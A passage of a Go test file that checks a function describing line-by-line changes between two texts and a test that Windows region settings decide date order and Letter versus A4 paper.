		{"a\nb\nc\nd\ne\n", "a\nc\nd\nE\n", " What changed (- was, + is now):\n```\n@@ line 2 @@\n- b\n@@ line 4 @@\n- e\n+ E\n```"},
		{"a", "b", " What changed (- was, + is now):\n```\n@@ line 1 @@\n- a\n+ b\n```"},
		{"a\nb\n", "c\nd\n", " All of it changed."}, {"a\n", "a", " Only the blank line at its end changed."}, {"a\n", "a\nb\n", " What changed (- was, + is now):\n```\n@@ line 2 @@\n+ b\n```"},
		{many(100, same), many(100, func(i int) string { return fmt.Sprint("line ", i, map[bool]string{true: "!"}[i%5 != 0]) }), " Most of it changed: 80 lines taken out, 80 put in."},
	} {
		if got := changedLines([]byte(c[0]), []byte(c[1])); got != c[2] {
			t.Errorf("%.40q to %.40q: %q", c[0], c[1], got)
		}
	}
	got := changedLines([]byte(many(200, same)), []byte(many(200, func(i int) string { return fmt.Sprint("line ", i, map[bool]string{true: "!"}[i%5 == 0]) })))
	if n := strings.Count(got, "\n- ") + strings.Count(got, "\n+ "); n != changesMax || !strings.HasSuffix(got, "``` and 50 changed lines more.") {
		t.Errorf("many changes: %d of them, …%s", n, got[len(got)-60:])
	}
	long := strings.Repeat("x", 5000)
	if got = changedLines([]byte(long+"a"+long), []byte(long+"b"+long)); len(got) > 500 || !strings.Contains(got, "xa") || !strings.Contains(got, "xb") {
		t.Errorf("a long line: %s", got)
	}
	big := func(end string) []byte {
		return []byte(many(30_000, func(i int) string { return fmt.Sprint(i) + end }))
	}
	if got = changedLines(big("a"), big("b")); got != " Much of it changed, between lines 1 and 30,000." {
		t.Errorf("a big one: %s", got)
	}
}

// On Windows dates and paper go by the region it's set to: no variable says it there.
func TestDatesAndPaperGoByWindowsRegion(t *testing.T) {
	system, country, region := deskOS, regionOfWindows, paperRegion
	t.Cleanup(func() { deskOS, regionOfWindows, paperRegion = system, country, region })
	deskOS, paperRegion = "windows", findRegion
	t.Setenv("LANG", "en_US.UTF-8") // a Unix program's
	const march4, april3 = 46085, 46115
	for is, want := range map[string]struct {
		day    float64
		letter bool
	}{"GB": {april3, false}, "DE": {april3, false}, "001": {april3, false}, "US": {march4, true}, "CA": {april3, true}, "": {march4, true}} {
		regionOfWindows = func() string { return is }
		if day, _, ok := dateOf("03/04/2026"); !ok || day != want.day {
			t.Errorf("with %q 03/04/2026 is day %v", is, day)
		}
		if letterPaper() != want.letter {
			t.Errorf("with %q pages are Letter: %v", is, letterPaper())
		}
	}
}
